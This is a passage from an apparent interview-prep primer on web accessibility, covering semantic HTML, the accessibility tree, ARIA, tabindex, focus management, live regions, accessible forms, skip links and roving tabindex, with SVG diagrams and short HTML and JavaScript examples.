  <rect fill="none" stroke="currentColor" stroke-opacity=".45" stroke-width="1.2" stroke-dasharray="4 3" x="174" y="134" width="216" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="154.1" text-anchor="middle">no role: it is just text</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="169.1" text-anchor="middle">focus: no</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="184.1" text-anchor="middle">Enter and Space: no</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="208" width="130" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="235.6" text-anchor="middle">&lt;div role=</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="250.6" text-anchor="middle">"button"&gt;</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="140,239 164,239"/>
  <path fill="currentColor" fill-opacity=".8" d="M172,239L164,243.5L164,234.5Z"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="174" y="208" width="216" height="62" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="228.1" text-anchor="middle">role: button, name: Save</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="243.1" text-anchor="middle">focus: no, add tabindex</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="282" y="258.1" text-anchor="middle">keys: no, add keydown</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="292" text-anchor="middle">ARIA describes; it adds no behaviour.</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="307" text-anchor="middle">Start from the native element.</text>
</svg>
```

**Key terms**

- **Semantic HTML** — using elements for their meaning (`<button>`, `<nav>`, `<main>`, `<h1>`), so behaviour and semantics come built in.
- **Accessibility tree** — the role/name/state tree the browser exposes to assistive tech, derived from the DOM.
- **ARIA** — Accessible Rich Internet Applications: `role`, `aria-*` states/properties that *describe* semantics ARIA doesn't add behaviour.
- **Role** — what an element *is* (`button`, `dialog`, `navigation`). **State/property** — its condition (`aria-expanded`, `aria-checked`, `aria-disabled`).
- **Accessible name** — the label a screen reader announces (from `<label>`, `aria-label`, `aria-labelledby`, `alt`, or text content).
- **Focus management** — deliberately moving/trapping keyboard focus (open a modal → focus it; close → return focus).
- **`tabindex`** — `0` (focusable, in natural order), `-1` (focusable only via script, not Tab), positive values (avoid — they break order).
- **Focus trap** — keeping Tab focus inside an open modal so it can't wander to the page behind.
- **Skip link** — a hidden "Skip to content" link so keyboard users bypass the nav.
- **Live region** — `aria-live` area whose changes the screen reader announces without moving focus.
- **Roving tabindex** — a composite-widget pattern where one item is tabbable and arrow keys move focus among the rest.

**Why interviewers ask this**

A11y is a fast senior/junior discriminator because the wrong instinct is so common: juniors build interactive UI out of `<div>`s and `<span>`s with click handlers, then bolt on ARIA and think it's "accessible." Seniors reach for the native element first, know that ARIA describes but doesn't behave, and can talk about focus management, keyboard operability, and the accessibility tree. Interviewers ask "make this custom dropdown accessible" or "what's wrong with `<div onclick>`" because the answers reveal whether you understand the *platform contract* — and because a11y bugs are correctness bugs that also carry legal (ADA/WCAG), SEO, and general-robustness consequences. It also correlates: engineers who use semantic HTML tend to write cleaner, more maintainable markup overall.

**Common confusions**

- "ARIA makes things accessible" — ARIA *describes* semantics; it adds no behaviour. `role="button"` needs `tabindex` + key handlers to actually work.
- "A `<div>` with an onclick is a button" — it's invisible to screen readers, not keyboard-focusable, and doesn't fire on Enter/Space.
- "More ARIA is better" — wrong ARIA is *worse than none*; incorrect roles actively mislead. Prefer native elements.
- "Accessibility is a visual/design task" — the hard parts are semantics, keyboard, and focus — pure engineering.
- "Placeholder text is a label" — it isn't; it vanishes on input and isn't reliably announced. Use a real `<label>`.
- "Screen readers read the CSS-styled page" — they read the **accessibility tree**, which ignores your visual layout; `display:none` removes content from it entirely.

**What follows from this topic**

Accessibility touches every other front-end topic. It depends on **semantic HTML and the DOM** (the Browser Basics / DOM topic). **Focus management** on route change is a Rendering Strategies / History API concern (an SPA that swaps content without moving focus strands screen-reader users). **Live regions** are how you announce the loading/error/empty states from the Data Fetching topic. It overlaps with **SEO** because semantic markup and accessible names are what crawlers read too. And it connects to **testing** (the Testing primer): Testing Library queries *by role* precisely because that's what users and assistive tech perceive — accessible code is more testable code.

### Q1. Why is semantic HTML the foundation of accessibility?

Because native semantic elements carry **behaviour, semantics, and keyboard support built in**, and the accessibility tree is populated from them automatically. A `<button>`:

- appears in the accessibility tree as `role="button"` with an accessible name,
- is **keyboard-focusable** and in the natural tab order,
- **fires on Enter and Space**,
- and gets native focus styling and disabled handling.

A `<div onclick>` gives you *none* of that. To match a real button you'd have to add `role="button"`, `tabindex="0"`, `keydown` handlers for Enter and Space, `aria-disabled` handling, and focus styles — and you'd still miss edge cases the browser handles.

```html
<!-- Free: focusable, keyboard-operable, announced as a button -->
<button onclick="save()">Save</button>

<!-- Broken: invisible to screen readers, not keyboard-operable -->
<div onclick="save()">Save</div>
```

The principle is **"use the platform."** Semantic HTML (`<button>`, `<a>`, `<nav>`, `<main>`, `<header>`, `<ul>`, `<label>`, `<table>`) is the cheapest, most reliable accessibility you can ship. The first question to ask of any interactive UI is "is there a native element for this?" — and there almost always is. ARIA exists only to fill the genuine gaps native HTML leaves.

### Q2. What is the accessibility tree?

The **accessibility tree** is a parallel structure the browser builds from the DOM, containing only what assistive technology needs: each node's **role** (what it is), **name** (what it's called), **state** (checked, expanded, disabled), and **value**. The browser exposes this tree to screen readers, voice-control, and switch devices through the operating system's accessibility APIs.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 238" role="img" aria-label="Four DOM elements and what each becomes in the accessibility tree" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">From the DOM to the accessibility tree</text>
  <text x="97" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">DOM</text>
  <text x="303" y="42" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Accessibility tree</text>
  <rect x="14" y="52" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="97.0" y="70.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">&lt;button&gt;Save&lt;/button&gt;</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="180.0,66.0 213.0,66.0"/>
  <path d="M220.0,66.0L213.0,70.0L213.0,62.0Z" fill="var(--accent)"/>
  <rect x="220" y="52" width="166" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="303.0" y="70.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">button "Save"</text>
  <rect x="14" y="90" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="97.0" y="108.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">&lt;input id=e&gt;</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="180.0,104.0 213.0,104.0"/>
  <path d="M220.0,104.0L213.0,108.0L213.0,100.0Z" fill="var(--accent)"/>
  <rect x="220" y="90" width="166" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="303.0" y="108.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">textbox "Email"</text>
  <rect x="14" y="128" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="97.0" y="146.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">&lt;div&gt;hello&lt;/div&gt;</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="180.0,142.0 213.0,142.0"/>
  <path d="M220.0,142.0L213.0,146.0L213.0,138.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="220" y="128" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="303.0" y="146.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">text "hello", no role</text>
  <rect x="14" y="166" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="97.0" y="184.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">&lt;div onclick&gt;X&lt;/div&gt;</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="180.0,180.0 213.0,180.0"/>
  <path d="M220.0,180.0L213.0,184.0L213.0,176.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="220" y="166" width="166" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="303.0" y="184.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no role, no focus</text>
  <text x="200" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The textbox takes its name from its label.</text>
  <text x="200" y="230" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A screen reader reads the right side, not the visual layout.</text>
</svg>
```

```text
DOM                          Accessibility tree
<button>Save</button>   →    button "Save"
<input id=e>            →    textbox "Email"  (name from its <label>)
<div>hello</div>        →    (text "hello", no role)
<div onclick>X</div>    →    (nothing useful — no role, not focusable)
```

Two consequences worth stating in an interview:

- A screen reader reads the **accessibility tree, not your visual layout.** CSS positioning, colours, and z-index are invisible to it; what matters is roles and names. So a page can *look* fine and be completely unusable to a screen reader.
- `display:none` and `visibility:hidden` **remove** an element from the accessibility tree (good for genuinely hidden content, bad if you meant to hide it only visually — for that use a visually-hidden CSS class that keeps it in the tree, or `aria-hidden` to do the reverse).

Getting the accessibility tree right *is* the job; everything else in this topic is a means to that end.

### Q3. What's wrong with building a button out of a `<div>`, and how do you fix it?

A `<div>` with a click handler fails four ways: it's **not in the accessibility tree** as interactive (screen readers skip it), it's **not keyboard-focusable** (Tab passes it by), it **doesn't respond to Enter/Space**, and it has no disabled/pressed semantics.

The correct fix is almost always **use a `<button>`.** If you're truly forced to use a div (a constraint you should push back on), you must re-implement everything the button gave you:

```html
<div role="button" tabindex="0" onclick="save()"
     onkeydown="if(event.key==='Enter'||event.key===' '){event.preventDefault();save()}">
  Save
</div>
```

That's `role="button"` (announce it), `tabindex="0"` (make it focusable and in tab order), and a `keydown` handler for **both Enter and Space** (native buttons fire on both; Space also needs `preventDefault` to stop the page scrolling). And you *still* lack native disabled handling, form submission, and the browser's focus ring behaviour.

The interview point: this is a perfect illustration of **"ARIA describes, it doesn't behave."** `role="button"` alone changes the announcement but not the behaviour — the JavaScript is doing all the real work that `<button>` would have done for free. So don't; use the element.

### Q4. Explain the golden rule "no ARIA is better than bad ARIA."

ARIA overrides what the browser would otherwise infer, so a **wrong** ARIA attribute doesn't just fail to help — it **actively misleads** assistive-technology users, which is worse than plain (if incomplete) markup.

Examples of bad ARIA doing harm:

- `role="button"` on an actual `<a href>` — now the screen reader announces "button" but it behaves like a link; the user's mental model is wrong.
- `aria-hidden="true"` on something focusable — the screen reader ignores it, but a keyboard user can still Tab to an element the reader won't announce ("focusable but hidden" — deeply confusing).
- A stale `aria-expanded="false"` that JavaScript forgets to update — the reader says "collapsed" while the menu is open.

The rule follows from a simple asymmetry: **native semantics are usually right by default; ARIA is a manual override you can get wrong.** So the priority order is: (1) use the correct **native element**; (2) if none exists, add the **minimum** ARIA to describe it; (3) keep every ARIA state **in sync** with reality in JS. A `<div role="button">` you keep perfectly synced is *fine* — but a real `<button>` you can't desync is better. When unsure whether an ARIA attribute is correct, leaving it off is the safer default.

### Q5. How does keyboard navigation work, and what does `tabindex` control?

Keyboard users navigate with **Tab** (next focusable element), **Shift+Tab** (previous), **Enter/Space** (activate), and **arrow keys** (within composite widgets). By default, **only interactive elements** (`<a href>`, `<button>`, `<input>`, `<select>`, `<textarea>`) are in the tab order, in DOM order.

`tabindex` adjusts this:

| Value | Effect |
|---|---|
| `tabindex="0"` | Focusable, inserted at its **natural DOM position** in tab order. Use to make a custom widget focusable. |
| `tabindex="-1"` | Focusable **only via script** (`el.focus()`), **not** by Tab. Use for focus targets you move to programmatically (a modal, an error summary). |
| `tabindex="1"` (positive) | **Avoid.** Jumps ahead of everything, breaking the natural order and creating a confusing tab sequence. |

The rules that matter: **never use positive tabindex** (it makes tab order unpredictable and unmaintainable), **don't add `tabindex="0"` to non-interactive text** (nothing to activate there — it just adds noise), and rely on **DOM order = tab order** by writing markup in a logical reading sequence rather than reordering visually with CSS. If your tab order feels wrong, the fix is usually to reorder the DOM, not to sprinkle tabindex.

### Q6. What is focus management and why does it matter for modals and SPAs?

**Focus management** is deliberately moving keyboard focus to keep it where the user's attention should be. The browser handles this for full page loads; **you** must handle it whenever you change content dynamically.

Two canonical cases:

- **Modals/dialogs** — when a dialog opens, **move focus into it** (to the dialog or its first control), **trap** Tab inside it (so focus can't wander to the page behind), close on **Escape**, and on close **return focus** to the element that opened it. Otherwise a keyboard user's focus is stranded behind an invisible overlay. (A native `<dialog>` with `showModal()` does most of this for you.)

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 250" role="img" aria-label="Focus moves from the opener into the dialog, cycles inside it, and returns on close" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Focus in, around, and back out</text>
  <rect x="14" y="34" width="372" height="168" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="24" y="52" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">page behind</text>
  <rect x="26" y="98" width="86" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="69.0" y="117.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">opener</text>
  <rect x="200" y="48" width="170" height="142" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="285" y="66" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">dialog</text>
  <rect x="216" y="76" width="110" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="271.0" y="93.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">first control</text>
  <rect x="216" y="112" width="110" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="271.0" y="129.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">next control</text>
  <rect x="216" y="148" width="110" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="271.0" y="165.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">last control</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="271.0,102.0 271.0,105.0"/>
  <path d="M271.0,112.0L267.0,105.0L275.0,105.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="271.0,138.0 271.0,141.0"/>
  <path d="M271.0,148.0L267.0,141.0L275.0,141.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="326.0,161.0 350.0,161.0 350.0,89.0 333.0,89.0"/>
  <path d="M326.0,89.0L333.0,85.0L333.0,93.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="69.0,98.0 69.0,84.0 209.0,84.0"/>
  <path d="M216.0,84.0L209.0,88.0L209.0,80.0Z" fill="var(--accent)"/>
  <text x="76" y="78" text-anchor="start" font-size="11.5" fill="var(--accent)">1. on open</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,170.0 69.0,170.0 69.0,135.0"/>
  <path d="M69.0,128.0L73.0,135.0L65.0,135.0Z" fill="var(--accent)"/>
  <text x="76" y="162" text-anchor="start" font-size="11.5" fill="var(--accent)">3. Escape, close</text>
  <text x="200" y="222" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">2. Tab goes round inside the dialog, never to the page.</text>
  <text x="200" y="239" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">A native dialog with showModal() does most of this.</text>
</svg>
```

- **SPA route changes** — clicking a client-side link swaps content without a page reload, so focus stays on the now-gone link and the screen reader announces *nothing*. On route change you should **move focus to the new page's heading** (or a container) and often announce the new page title via a live region, mirroring what a real navigation would do.

```javascript
// On modal open
previouslyFocused = document.activeElement;
dialog.querySelector('button, [tabindex]')?.focus();   // move focus in
// On close
previouslyFocused.focus();                              // return it
```

The through-line: dynamic UI silently breaks the focus behaviour that full page loads give for free. Restoring it is pure engineering, and it's the single most commonly missed a11y requirement in SPAs.

### Q7. How do you give an element an accessible name, and what's the priority order?

An element's **accessible name** is what a screen reader announces for it. There are several sources, and the browser resolves them in a defined **priority order** (highest first):

1. **`aria-labelledby`** — points to other element(s) whose text becomes the name (wins over everything).
2. **`aria-label`** — a string you supply directly.
3. **Native labelling** — a `<label for>` for form controls, `alt` for images, the `<caption>` for a table, or the element's **text content** for a button/link.
4. **`title`** attribute — last-resort fallback (unreliable; don't depend on it).

```html
<label for="email">Email</label><input id="email">   <!-- name: "Email" -->
<button aria-label="Close">✕</button>                 <!-- name: "Close" (icon-only) -->
<img src="logo.png" alt="Acme home">                  <!-- name: "Acme home" -->
<nav aria-labelledby="nav-h"><h2 id="nav-h">Main</h2>…</nav>
```

The practical guidance: **prefer visible, native labels** — a `<label>` associated with an input is better than `aria-label` because it's visible, clickable, and can't silently drift. Reach for `aria-label`/`aria-labelledby` when there's no visible text (an icon-only button) or when you need to distinguish repeated controls ("Edit" appearing on ten rows → `aria-label="Edit alice's profile"`). A control with **no** accessible name is announced as just "button"/"edit text," which is useless — every interactive element needs a name.

### Q8. What are live regions and when do you need them?

A **live region** is an element marked with `aria-live` whose content changes the screen reader **announces automatically, without moving focus**. You need them because dynamic updates that don't involve focus — a search-result count, a "Saved" toast, a form error, a chat message — are otherwise **completely silent** to a screen reader; the user has no idea anything happened.

```html
<div aria-live="polite" id="status"></div>   <!-- announced when it changes -->
<script>
  document.getElementById('status').textContent = '3 results found';
</script>
```

The politeness levels:

- **`aria-live="polite"`** — announces at the next pause; use for most updates (status, results count, "saved"). The default choice.
- **`aria-live="assertive"`** — interrupts immediately; reserve for **urgent** messages (a critical error, a session-timeout warning). Overusing assertive is hostile.
- Convenience roles: `role="status"` (≈ polite), `role="alert"` (≈ assertive) do the same with one attribute.

Two gotchas: the live region must **already exist in the DOM** when it's empty and *then* be updated — injecting a new element that's *born* with the text often isn't announced. And this is the accessibility half of the loading/error/empty states from the Data Fetching topic: rendering "No results" isn't enough; it must land in a live region to actually be heard.

### Q9. How do you make an accessible form with proper error handling?

Four requirements, all of which are pure markup/behaviour:

1. **Every field has a real `<label>`** associated by `for`/`id` (not a placeholder, which vanishes and isn't reliably announced).
2. **Errors are programmatically linked** to their field via `aria-describedby`, and the field is marked `aria-invalid="true"` so the reader announces "invalid" plus the error text when the user focuses it.
3. **On submit failure, move focus** to the first invalid field (or to an error summary), so the keyboard user isn't left guessing.
4. **Announce** the error via a live region / `role="alert"` if it appears without a focus change.

```html
<label for="email">Email</label>
<input id="email" type="email" aria-invalid="true" aria-describedby="email-err">
<p id="email-err" role="alert">Enter a valid email address.</p>
```

Additional wins for free from the platform: use the right `type` (`email`, `tel`, `number`) for mobile keyboards and native validation, `required`/`autocomplete` attributes, and group related controls with `<fieldset>`/`<legend>` (essential for radio groups). The recurring mistakes are **placeholder-as-label** (fails the moment the user types), **colour-only error signalling** (a red border alone is invisible to colour-blind and screen-reader users — pair it with text and `aria-invalid`), and **errors that aren't linked or announced** so a screen-reader user knows *that* submission failed but not *why* or *where*.

### Q10. Why is accessibility also an SEO and correctness concern?

Because the same signals that help assistive tech help **search crawlers** and make code **more robust and testable** — a11y isn't a separate feature, it's a symptom of correct markup.

- **SEO overlap** — search engines parse the DOM much like a screen reader: semantic headings (`<h1>`–`<h6>`) map your content hierarchy, `alt` text describes images for image search and gives context, `<nav>`/`<main>`/`<article>` landmarks and descriptive link text all feed ranking and rich results. Semantic HTML is good SEO *and* good a11y with one set of markup.
- **Correctness/robustness** — accessible markup degrades gracefully: a real `<a href>` works without JS, a real `<form>` submits without JS, semantic structure survives a stylesheet failing to load. Building interactivity out of `<div>`s couples everything to JavaScript succeeding.
- **Testability** — Testing Library (see the Testing primer) queries **by role and accessible name** (`getByRole('button', { name: 'Save' })`) precisely because that's what a user perceives. If your button is a nameless `<div>`, it's hard to test *and* inaccessible — the same defect. Accessible code is more testable code.

So the argument to make in an interview: you don't "add accessibility" at the end; you get it, plus SEO and testability, by using the platform correctly from the start. It's a **quality** signal, not a compliance checkbox.

### Q11. How would you make a custom dropdown/combobox accessible?

A custom `<div>`-based dropdown needs you to reconstruct everything a native `<select>` provides. If a native `<select>` (or a `<datalist>`) meets the need, **use it** — it's fully accessible for free. When custom styling forces a bespoke widget, follow the **ARIA Authoring Practices** combobox/listbox pattern:

- **Roles**: the trigger has `role="combobox"` (or is a button), the popup has `role="listbox"`, each option `role="option"`.
- **States**, kept in sync in JS: `aria-expanded` on the trigger (open/closed), `aria-selected` on the chosen option, `aria-activedescendant` pointing at the visually-highlighted option.
- **Keyboard**: Enter/Space and Arrow-Down open it; **Up/Down arrows** move the highlight; **Enter** selects; **Escape** closes and returns focus to the trigger; Home/End jump to first/last; typing filters.
- **Focus**: use **`aria-activedescendant`** (focus stays on the input, the attribute points to the "virtually focused" option) or **roving tabindex** (real focus moves among options).
- **Accessible name** on the trigger, and the listbox associated so the reader announces the role and selected value.

The takeaway for the interview: this is genuinely hard, which is exactly *why* "no ARIA beats bad ARIA" and "use the native element" matter — a half-built custom dropdown is worse for users than the plain `<select>` it replaced. Reach for a well-tested library or the native control before hand-rolling this.

### Q12. What is a skip link and why does it exist?

A **skip link** is a "Skip to main content" link, usually the very first focusable element on the page, that jumps a keyboard user past the repeated navigation straight to the main content.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 226" role="img" aria-label="Without a skip link Tab passes every nav link, with one it jumps straight to main" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">What Tab meets first on the page</text>
  <rect x="14" y="34" width="160" height="28" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="94.0" y="52.2" text-anchor="middle" font-size="11.5" font-weight="600" fill="currentColor">Skip to main content</text>
  <text x="182" y="66" text-anchor="start" font-size="11" fill="currentColor" fill-opacity=".85">first focusable element</text>
  <rect x="14" y="82" width="160" height="24" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94.0" y="98.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nav link</text>
  <rect x="14" y="112" width="160" height="24" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94.0" y="128.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nav link</text>
  <rect x="14" y="142" width="160" height="24" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="94.0" y="158.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nav link</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="94.0,62.0 94.0,75.0"/>
  <path d="M94.0,82.0L90.0,75.0L98.0,75.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="30.0,166.0 30.0,177.0"/>
  <path d="M30.0,184.0L26.0,177.0L34.0,177.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="184" y="128" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">long nav:</text>
  <text x="184" y="144" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">a Tab per link</text>
  <rect x="14" y="184" width="372" height="30" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="203.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">main</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="174.0,48.0 350.0,48.0 350.0,177.0"/>
  <path d="M350.0,184.0L346.0,177.0L354.0,177.0Z" fill="var(--accent)"/>
  <text x="342" y="100" text-anchor="end" font-size="11.5" fill="var(--accent)">Enter: jump</text>
</svg>
```

```html
<a href="#main" class="skip-link">Skip to main content</a>
...
<nav>...long navigation...</nav>
<main id="main" tabindex="-1">...</main>
```

It exists because **keyboard and screen-reader users encounter the nav on every single page**, and without a skip link they must Tab through *all* of it — potentially dozens of links — before reaching the actual content, on every navigation. A sighted mouse user just clicks past it; a keyboard user can't.

Implementation details that matter: the skip link is typically **visually hidden until focused** (so it appears when a keyboard user Tabs to it but doesn't clutter the visual design), it must be the **first** focusable element to be useful, and the target (`<main id="main">`) often needs `tabindex="-1"` so that focus actually lands there when activated (some browsers won't focus a non-interactive target otherwise). It's a small, cheap, high-impact fix, and its presence is a quick signal that a team takes keyboard accessibility seriously. Landmark regions (`<main>`, `<nav>`) also let screen-reader users jump directly, but skip links serve keyboard-only (non-SR) users too.

### Q13. Explain roving tabindex.

**Roving tabindex** is a keyboard pattern for **composite widgets** — toolbars, menus, radio groups, grids, tab lists — where the whole group should be **one Tab stop**, and arrow keys move focus *within* it.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 250" role="img" aria-label="Tab enters a toolbar at the item with tabindex 0 and an arrow key moves that 0 to the next item" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Roving tabindex: one Tab stop</text>
  <rect x="40" y="68" width="320" height="60" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="50" y="76" width="96" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="98.0" y="93.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Bold</text>
  <text x="98" y="117" text-anchor="middle" font-size="12.5" font-weight="600" fill="var(--accent)">0</text>
  <rect x="152" y="76" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="93.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Italic</text>
  <text x="200" y="117" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">-1</text>
  <rect x="254" y="76" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="93.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Underline</text>
  <text x="302" y="117" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">-1</text>
  <rect x="40" y="168" width="320" height="60" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <rect x="50" y="176" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="193.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Bold</text>
  <text x="98" y="217" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">-1</text>
  <rect x="152" y="176" width="96" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200.0" y="193.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Italic</text>
  <text x="200" y="217" text-anchor="middle" font-size="12.5" font-weight="600" fill="var(--accent)">0</text>
  <rect x="254" y="176" width="96" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="193.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Underline</text>
  <text x="302" y="217" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">-1</text>
  <text x="108" y="42" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Tab enters here</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="98.0,34.0 98.0,69.0"/>
  <path d="M98.0,76.0L94.0,69.0L102.0,69.0Z" fill="var(--accent)"/>
